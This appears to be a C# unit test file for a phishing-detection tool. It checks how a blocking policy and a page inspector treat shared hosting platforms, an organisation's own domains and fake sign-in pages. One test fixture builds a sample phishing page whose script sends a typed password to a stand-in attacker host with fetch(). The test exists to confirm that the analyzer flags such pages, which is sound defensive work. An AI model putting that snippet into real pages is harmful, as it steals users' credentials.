using Microsoft.Extensions.Options;
using NineLives.Core.Configuration;
using NineLives.Core.Models;
using NineLives.Core.Services;
using NineLives.Orchestrator.Defender;
using Xunit;

namespace NineLives.Tests;

/// <summary>
/// A platform that many use must not be blocked, but its name says nothing about the page that one customer has put there.
/// </summary>
public sealed class SharedPlatformTests
{
    private const string Password = "<input type='password' name='p'>";

    private static readonly IndicatorPolicy Policy = new(new SsrfGuard(), Options.Create(new DefenderOptions()), Options.Create(new SentinelOptions()));

    [Theory]
    [InlineData("evil-login.pages.dev")]
    [InlineData("a.evil-login.workers.dev")]
    [InlineData("evil-login.github.io")]
    [InlineData("evil-login.azurewebsites.net")]
    [InlineData("evil-login.azurefd.net")]
    [InlineData("evil.blob.core.windows.net")]
    [InlineData("evil.z13.web.core.windows.net")]
    [InlineData("evil.s3.amazonaws.com")]
    [InlineData("evil.s3.dualstack.eu-west-1.amazonaws.com")]
    [InlineData("evil.s3-website-us-east-1.amazonaws.com")]
    [InlineData("d111111abcdef8.cloudfront.net")]
    [InlineData("evil.onmicrosoft.com")]
    [InlineData("evil.zendesk.com")]
    public void SiteOfOneCustomer_CanBeBlocked(string host)
    {
        Assert.Null(Policy.GetRefusal(new ExtractedIoc(IocType.Domain, host, host)));
        Assert.Null(Policy.GetRefusal(new ExtractedIoc(IocType.Url, $"https://{host}/", host)));
    }

    /// <summary>Everybody in the organisation uses its service desk.</summary>
    [Theory]
    [InlineData("contoso.zendesk.com")]
    [InlineData("contoso.service-now.com")]
    [InlineData("contoso.onmicrosoft.com")]
    [InlineData("contoso-my.sharepoint.com")]
    [InlineData("www.contoso.com")]
    public void OwnSite_IsNeitherBlockedNorSearched(string host)
    {
        var policy = new IndicatorPolicy(new SsrfGuard(), Options.Create(new DefenderOptions { ProtectedDomains = ["contoso.com"] }), Options.Create(new SentinelOptions()));
        ExtractedIoc[] iocs = [new(IocType.Domain, host, host), new(IocType.Url, $"https://{host}/", host)];

        Assert.All(iocs, ioc => Assert.Equal("belongs to your organisation", policy.GetRefusal(ioc)));
        Assert.Null(DefenderHuntingQuery.Build(iocs, new SsrfGuard(), policy));
        Assert.All(DefenderHuntingQuery.Skipped(iocs, new SsrfGuard(), policy), s => Assert.Equal("belongs to your organisation", s.Reason));

        // A page there that someone has changed can be found
        Assert.Contains($"https://{host}/a", DefenderHuntingQuery.Build([new(IocType.Url, $"https://{host}/a?b=1", host)], new SsrfGuard(), policy));
    }

    [Theory]
    [InlineData("www.zendesk.com")]
    [InlineData("support.service-now.com")]
    [InlineData("pages.dev")]
    [InlineData("github.io")]
    [InlineData("onmicrosoft.com")]
    [InlineData("zendesk.com")]
    [InlineData("wd3.myworkday.com")]
    [InlineData("contoso.sharepoint.com")]
    [InlineData("blob.core.windows.net")]
    [InlineData("z13.web.core.windows.net")]
    [InlineData("s3.amazonaws.com")]
    [InlineData("s3.eu-west-1.amazonaws.com")]
    [InlineData("storage.googleapis.com")]
    [InlineData("raw.githubusercontent.com")]
    [InlineData("login.microsoftonline.com")]
    public void WholePlatform_IsNotBlocked(string host)
    {
        Assert.NotNull(Policy.GetRefusal(new ExtractedIoc(IocType.Domain, host, host)));
        Assert.NotNull(Policy.GetRefusal(new ExtractedIoc(IocType.Url, $"https://{host}/", host)));
        Assert.Null(Policy.GetRefusal(new ExtractedIoc(IocType.Url, $"https://{host}/evil/login.html", host)));
    }

    /// <summary>Most phishing pages are at a hoster, so its good name must not speak for them.</summary>
    [Theory]
    [InlineData("evil-login.pages.dev")]
    [InlineData("evil.z13.web.core.windows.net")]
    [InlineData("evil-login.azurewebsites.net")]
    [InlineData("evil.eastus.cloudapp.azure.com")]
    [InlineData("s3.eu-west-1.amazonaws.com")]
    [InlineData("d111111abcdef8.cloudfront.net")]
    [InlineData("storage.googleapis.com")]
    [InlineData("script.google.com")]
    [InlineData("evil.global.ssl.fastly.net")]
    [InlineData("sign-in.example.net")]
    public void PageAtAHoster_IsJudgedLikeAnyOther(string host)
    {
        Assert.True(PageInspector.Inspect($"<title>Sign in to your account</title>Microsoft {Password}", new Uri($"https://{host}/a/")).Score >= 60);
        Assert.Equal(25, PageInspector.Inspect($"<form action='https://{host}/a'>{Password}</form>", new Uri("https://garden.example/")).Score);
        Assert.Equal(ThreatVerdict.Suspicious, new StaticArtifactAnalyzer(new IocExtractor()).Analyze("a.html", System.Text.Encoding.ASCII.GetBytes($"<html>{Password}<script>fetch('https://{host}/a', {{ body: p.value }})</script></html>")).Verdict);
    }

    [Theory]
    [InlineData("login.microsoftonline.com")]
    [InlineData("login.windows.net")]
    [InlineData("contoso.okta.com")]
    [InlineData("accounts.google.com")]
    public void SignInOfAKnownProvider_IsNoPhishing(string host)
    {
        Assert.Equal(0, PageInspector.Inspect($"<title>Sign in to your account</title>Microsoft {Password}", new Uri($"https://{host}/a/")).Score);
        Assert.Equal(0, PageInspector.Inspect($"<form action='https://{host}/a'>{Password}</form>", new Uri("https://garden.example/")).Score);
    }
}
